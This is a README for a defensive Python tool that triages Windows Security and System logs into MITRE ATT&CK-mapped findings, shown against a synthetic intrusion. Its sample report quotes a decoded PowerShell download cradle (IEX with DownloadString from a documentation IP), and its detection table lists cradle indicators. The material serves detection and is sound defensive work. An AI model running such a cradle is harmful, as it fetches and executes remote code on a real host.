# winlog-triage

[![tests](https://github.com/Kassim20056/security-portfolio/actions/workflows/tests.yml/badge.svg)](https://github.com/Kassim20056/security-portfolio/actions/workflows/tests.yml)
![python](https://img.shields.io/badge/python-3.10%2B-blue)
![deps](https://img.shields.io/badge/dependencies-none-brightgreen)
![license](https://img.shields.io/badge/license-MIT-lightgrey)

Offline first-pass triage of Windows event logs for incident responders.
Point it at an export of a host's Security and System logs and in under a second you get
MITRE ATT&CK-mapped findings, a full timeline, and a Markdown report that cites the exact
event records behind every claim.

## The problem

When a Windows host is suspected of compromise, the first questions are always the same:
*How did they get in? What did they do? Did they stay? Did they cover their tracks?*
The answers are usually sitting in the Security and System logs, buried among thousands of
routine events. An analyst scrolling Event Viewer can take hours to find the ten that matter.

winlog-triage does that first pass automatically, so the analyst starts from a short list
of leads instead of a raw log, and every lead points back to the records that prove it.

## What it detects

| Rule | Event IDs | ATT&CK | What it catches |
|---|---|---|---|
| Brute force / password spray | 4625 | T1110.001 / T1110.003 | ≥5 failures from one source in 5 min; ≥4 distinct accounts = spray. External sources rated higher. |
| Success after failures | 4625 → 4624 | T1078 | The moment a guessing attack turned into a working logon (rated **critical**). |
| RDP from the internet | 4624 (type 10) | T1133 | Remote desktop logons straight from a public IP address. |
| Encoded / cradle PowerShell | 4688 | T1059.001 | `-EncodedCommand` (decoded for you), `IEX`, `DownloadString`, hidden window, `-nop`. |
| Account created | 4720 | T1136.001 | New local accounts. |
| Privileged group change | 4728 / 4732 / 4756 | T1098 | Members added to Administrators, Domain Admins, Backup Operators, RDP Users and similar. |
| Service installed | 7045 / 4697 | T1543.003 | New services; rated high when the binary lives in a user-writable path or is a script host. |
| Scheduled task created | 4698 | T1053.005 | New tasks, with the command and arguments pulled out of the task XML. |
| Log cleared | 1102 / 104 | T1070.001 | Anti-forensics: the Security or System log was wiped. |

## How it works

```mermaid
flowchart LR
    A[JSONL export<br/>Security + System] --> B[Hash input<br/>SHA-256]
    B --> C[Parse and normalise<br/>UTC, 100ns timestamps,<br/>two input shapes]
    C --> D[Detection rules<br/>9 ATT&CK-mapped checks]
    D --> E[report.md<br/>findings + tactic chain]
    D --> F[findings.json<br/>for SIEM / scripts]
    C --> G[timeline.csv<br/>every event, flagged ones tagged]
```

1. **Evidence integrity first.** The input file is SHA-256 hashed *before* it is parsed and the
   hash is printed in every report, so the findings are tied to one exact piece of evidence.
2. **Normalise.** Timestamps are converted to UTC (Windows writes 100-nanosecond precision, which
   Python cannot parse natively, so the parser handles it). Both a nested `data` shape and the flat
   shape many SIEMs export are accepted. Lines that fail to parse are **reported, never silently
   dropped**: a triage tool that hides missing evidence is worse than no tool.
3. **Detect.** Each rule is a short, readable function in [`winlog_triage/detections.py`](winlog_triage/detections.py).
   Brute force uses a sliding time window per source. "Success after failures" links a 4624 to the
   failures from the *same source on the same host*, which is what separates a real compromise
   from a user who mistyped a password.
4. **Report.** Findings are ordered in time, grouped by ATT&CK tactic to show how far an intrusion
   got, and each one lists the event record IDs that support it so the analyst can verify by hand.

## Quick start

No dependencies beyond Python 3.10+.

```bash
git clone https://github.com/Kassim20056/security-portfolio.git
cd security-portfolio/winlog-triage
python -m winlog_triage samples/compromise_story.jsonl -o triage-output --case DEMO-2026-001
```

Options:

```text
-o, --out-dir     folder for report.md, findings.json, timeline.csv (default triage-output)
--case            case name for the report header
--threshold N     failed logons that count as brute force (default 5)
--window M        brute-force window in minutes (default 5)
--fail-on LEVEL   exit with code 2 if any finding is at or above LEVEL (for pipelines)
```

### Collecting logs from a real machine

[`scripts/Export-WinlogTriage.ps1`](scripts/Export-WinlogTriage.ps1) is a read-only collection
script. Run it elevated on the host, or point it at `.evtx` files copied from an image:

```powershell
.\scripts\Export-WinlogTriage.ps1 -Hours 48 -OutFile C:\cases\ws01.jsonl
.\scripts\Export-WinlogTriage.ps1 -EvtxPath E:\evidence\Security.evtx -OutFile .\security.jsonl
```

It prints the SHA-256 of the export so you can record it in your case notes.
(The PowerShell script is not run in CI; the Python tool and its tests are.)

## Sample output

The repo ships a synthetic incident, [`samples/compromise_story.jsonl`](samples/compromise_story.jsonl),
built by [`samples/generate_sample.py`](samples/generate_sample.py). All hosts and accounts are
fictional and all IP addresses come from the documentation ranges (203.0.113.0/24, 198.51.100.0/24).
It contains normal user activity, a legitimate software service, a user who mistypes a password,
three internal failed logons on a file server (which must *not* alert), and an intrusion:
an RDP password spray from the internet, a successful logon, encoded PowerShell, a new admin
account, a malicious service, a scheduled task, and a cleared Security log.

```text
$ python -m winlog_triage samples/compromise_story.jsonl -o triage-output --case DEMO-2026-001
input   samples/compromise_story.jsonl  sha256=5f0650c319e13781...  events=33  rejected=1
F001  low       2026-12-01 01:56:00Z  WS-FIN-01   T1543.003  New service installed
F002  high      2026-12-01 02:14:00Z  WS-FIN-01   T1110.003  Password spraying
F003  critical  2026-12-01 02:14:00Z  WS-FIN-01   T1078      Successful logon after repeated failures
F004  medium    2026-12-01 02:16:40Z  WS-FIN-01   T1133      RDP logon from a public IP address
F005  high      2026-12-01 02:19:00Z  WS-FIN-01   T1059.001  Obfuscated or download-cradle PowerShell
F006  medium    2026-12-01 02:20:00Z  WS-FIN-01   T1136.001  User account created
F007  high      2026-12-01 02:20:30Z  WS-FIN-01   T1098      Account added to Administrators
F008  high      2026-12-01 02:22:00Z  WS-FIN-01   T1543.003  New service installed
F009  high      2026-12-01 02:23:00Z  WS-FIN-01   T1053.005  Scheduled task created
F010  high      2026-12-01 02:25:00Z  WS-FIN-01   T1070.001  Event log cleared
wrote   triage-output/report.md, triage-output/findings.json, triage-output/timeline.csv
```

Part of the generated report ([full report](docs/sample-report.md), [JSON](docs/sample-findings.json), [timeline](docs/sample-timeline.csv)):

> ### F005. Obfuscated or download-cradle PowerShell (high)
> svc_backup ran PowerShell that decodes to: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1').
>
> - **Parent:** `C:\Windows\System32\cmd.exe`
> - **Decoded command:** `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')`
> - **Indicators:** `-nop, -w hidden, downloadstring, iex`
> - **Evidence records:** 52025

> **Attack chain by ATT&CK tactic**
> - **Initial Access:** F003 (T1078), F004 (T1133)
> - **Execution:** F005 (T1059.001)
> - **Persistence:** F001 (T1543.003), F006 (T1136.001), F008 (T1543.003), F009 (T1053.005)
> - **Privilege Escalation:** F007 (T1098)
> - **Defense Evasion:** F010 (T1070.001)
> - **Credential Access:** F002 (T1110.003)

Note F001: the legitimate Adobe updater service is reported as **low**, not hidden. Triage should
surface everything relevant and let severity, not silence, separate the routine from the suspicious.

## Design decisions worth knowing

- **Findings are leads, not verdicts.** Every finding carries the record IDs it rests on, and the
  report says so at the top. An examiner verifies; the tool points.
- **"External" is defined explicitly.** Python's `ipaddress.is_private` treats documentation ranges
  like 203.0.113.0/24 as private, which would silently hide attacker IPs in lab data and training
  exercises. The tool uses an explicit list of internal networks (RFC 1918, CGNAT, loopback,
  link-local, IPv6 ULA) instead. There is a test for exactly this.
- **One compromise, one critical.** After a success-after-failures finding fires, the failure
  history for that source is reset, so a single intrusion does not flood the report.
- **No dependencies.** Standard library only, so it runs on an isolated analysis workstation with
  no internet access and no package installs.
- **Cleared logs are a boundary.** A 1102 means earlier events may be gone; the report states that
  plainly instead of implying the timeline is complete.

## Tests

```bash
pip install pytest
pytest -q
```

18 tests cover timestamp parsing (100 ns precision, time-zone offsets), both input shapes, the
evidence hash, rejected-line reporting, brute-force threshold boundaries and window logic,
spray vs brute-force labelling, internal vs external severity, linking success to failures only
from the same source, PowerShell decoding, benign PowerShell not alerting, service path severity,
non-privileged groups being ignored, the full sample attack chain, the CLI outputs and `--fail-on`,
and that the sample data regenerates byte for byte.

## Limitations and next steps

- Reads JSONL exports rather than raw `.evtx` binaries; the PowerShell script bridges that gap.
  Native `.evtx` parsing is the next step.
- Rules are hand-written. Loading community [Sigma](https://github.com/SigmaHQ/sigma) rules would
  widen coverage.
- Single-host logic. Correlating logon IDs (4624 `TargetLogonId`) across events and hosts would
  let it follow one session from logon to logoff and across lateral movement.
- Thresholds are fixed per run; per-environment baselines would cut noise on busy servers.

## Responsible use

This is a defensive tool for analysing logs you are authorised to examine. The bundled data is
synthetic. Do not commit real evidence to a public repository: `.gitignore` excludes `.evtx` and
`.jsonl` files outside `samples/`.

## License

MIT, see [LICENSE](LICENSE).
